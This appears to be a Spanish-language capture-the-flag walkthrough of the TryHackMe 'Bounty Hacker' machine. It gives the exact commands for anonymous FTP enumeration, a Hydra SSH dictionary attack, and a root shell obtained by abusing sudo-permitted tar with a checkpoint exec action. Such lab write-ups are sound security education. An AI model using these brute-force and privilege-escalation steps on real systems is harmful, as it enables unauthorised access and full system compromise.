+++
title = 'Bounty Hacker'
description = 'Bounty Hacker es una máquina Linux de dificultad fácil centrada en la enumeración FTP, el descubrimiento de credenciales y los ataques de contraseñas mediante SSH.'
date = '2026-12-20'
difficulty = 'Easy' 
draft = false
featured = false
icon = 'fa-solid fa-sack-dollar'
+++
# Objetivo

El objetivo es acceder a la máquina utilizando la información expuesta a través del servicio FTP y obtener privilegios de root aprovechando una configuración insegura de sudo.

## Habilidades

- Enumeración de puertos.
- Enumeración de FTP anónimo.
- Descubrimiento de credenciales.
- Fuerza bruta por SSH utilizando Hydra.
- Enumeración del sistema de archivos de Linux.
- Escalada de privilegios mediante sudo.

---

# 1. Reconocimiento

## Escaneo de puertos

Realizamos un escaneo con Nmap de los puertos identificados para obtener información sobre los servicios disponibles y sus versiones.

```bash
nmap -p 21,22,80 -sCV 10.128.155.168 -oN nmapscan
```

El escaneo devuelve los siguientes servicios:

```text
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
```

## Puertos abiertos encontrados

| Puerto | Servicio | Versión |
| --- | --- | --- |
| 21/TCP | FTP | vsftpd 3.0.5 |
| 22/TCP | SSH | OpenSSH 8.2p1 |
| 80/TCP | HTTP | Apache 2.4.41 |

Uno de los resultados más interesantes se obtiene del script `ftp-anon`:

```text
Anonymous FTP login allowed (FTP code 230)
```

Esto indica que el servidor FTP permite la autenticación anónima. Por este motivo, comenzamos a investigar este servicio.

---

# 2. Enumeración FTP

## Acceso FTP anónimo

Nos conectamos al servidor FTP utilizando el nombre de usuario `anonymous`.

```bash
ftp 10.128.155.168
```

```text
220 (vsFTPd 3.0.5)
Name (10.128.155.168:root): anonymous
230 Login successful.
```

El servidor acepta la conexión sin requerir credenciales asociadas a una cuenta de usuario específica.

Listamos el contenido del directorio FTP.

```text
ftp> dir
550 Permission denied.
200 PORT command successful. Consider using PASV.
150 Here comes the directory listing.
-rw-rw-r--    1 ftp ftp    418 Jun 07  2020 locks.txt
-rw-rw-r--    1 ftp ftp     68 Jun 07  2020 task.txt
226 Directory send OK.
```

Aunque el primer intento de listar el directorio devuelve un error, el cliente consigue recuperar el listado. Encontramos dos archivos interesantes: `task.txt` y `locks.txt`.

## Descubrimiento de credenciales

Tras recuperar los archivos, inspeccionamos su contenido de forma local, comenzando por `task.txt`.

```bash
cat task.txt
```

```text
1.) Protect Vicious.
2.) Plan for Red Eye pickup on the moon.

-lin
```

La lista de tareas está firmada por `lin`, lo que nos proporciona un posible nombre de usuario para el servicio SSH.

A continuación, inspeccionamos `locks.txt`.

```bash
cat locks.txt
```

```text
rEddrAGON
ReDdr4g0nSynd!cat3
[...]
```

El archivo contiene una lista de posibles contraseñas. Junto con el nombre de usuario obtenido de `task.txt`, disponemos de la información necesaria para intentar autenticarnos mediante SSH.

---

# 3. Acceso inicial

## Fuerza bruta por SSH

Utilizamos Hydra para realizar un ataque de diccionario contra el servicio SSH dentro del laboratorio de TryHackMe. El nombre de usuario es `lin` y utilizamos `locks.txt` como lista de contraseñas.

```bash
hydra -l lin -P locks.txt ssh://10.128.155.168
```

El ataque devuelve una contraseña válida para el usuario.

```text
[22][ssh] host: 10.128.155.168   login: lin   password: RedDr4gonSynd1cat3
1 of 1 target successfully completed, 1 valid password found
```

Utilizando las credenciales obtenidas con Hydra, podemos autenticarnos mediante SSH como `lin`.

```bash
ssh lin@10.128.155.168
```

## Obtención de la flag de usuario

Una vez dentro de la máquina, encontramos el archivo `user.txt` en el directorio Desktop del usuario.

```bash
cd ~/Desktop
ls -la
cat user.txt
```

```text
[REDACTED]
```

De esta forma obtenemos la primera flag de la máquina.

---

# 4. Escalada de privilegios

## Enumeración de permisos de sudo

Una vez que tenemos acceso al sistema, comprobamos qué comandos puede ejecutar el usuario actual con privilegios elevados.

```bash
sudo -l
```

Obtenemos el siguiente permiso:

```text
User lin may run the following commands on ip-10-128-155-168:
    (root) /bin/tar
```

Esta configuración permite a `lin` ejecutar `tar` como root mediante sudo. A diferencia de una regla NOPASSWD, este permiso requiere autenticación en la sesión registrada.

Aunque `tar` se utiliza normalmente para crear y extraer archivos, también permite ejecutar comandos externos a través de su funcionalidad de puntos de control.

## Explotación de tar

Aprovechamos esta funcionalidad para ejecutar una shell con privilegios de root.

```bash
sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

La opción `--checkpoint` establece un intervalo de puntos de control, mientras que `--checkpoint-action` especifica la acción que se ejecutará al alcanzar un punto de control. Como `tar` se ejecuta mediante sudo, la shell resultante se ejecuta con privilegios de root.

Verificamos nuestros privilegios utilizando `whoami`.

```text
# whoami
root
```

## Obtención de la flag de root

Con privilegios de root, podemos acceder al directorio `/root` y leer la flag final.

```bash
cd /root
ls
cat root.txt
```

```text
[REDACTED]
```

Obtenemos la flag final y completamos la máquina.

---

# 5. Conclusión

Bounty Hacker demuestra cómo el acceso anónimo a archivos sensibles, las credenciales expuestas y unos permisos de sudo inseguros pueden llevar al compromiso completo de un sistema Linux.

El acceso inicial se consigue enumerando el servicio FTP y realizando un ataque de diccionario contra SSH. Después, se consigue acceso como root aprovechando la funcionalidad de ejecución de comandos de `tar` mediante sudo.

## Vulnerabilidades identificadas

- Acceso FTP anónimo a archivos sensibles.
- Exposición de un nombre de usuario y posibles contraseñas.
- Autenticación SSH mediante una contraseña contenida en la lista de palabras expuesta.
- Permisos de sudo inseguros que permiten la ejecución de comandos como root mediante `tar`.
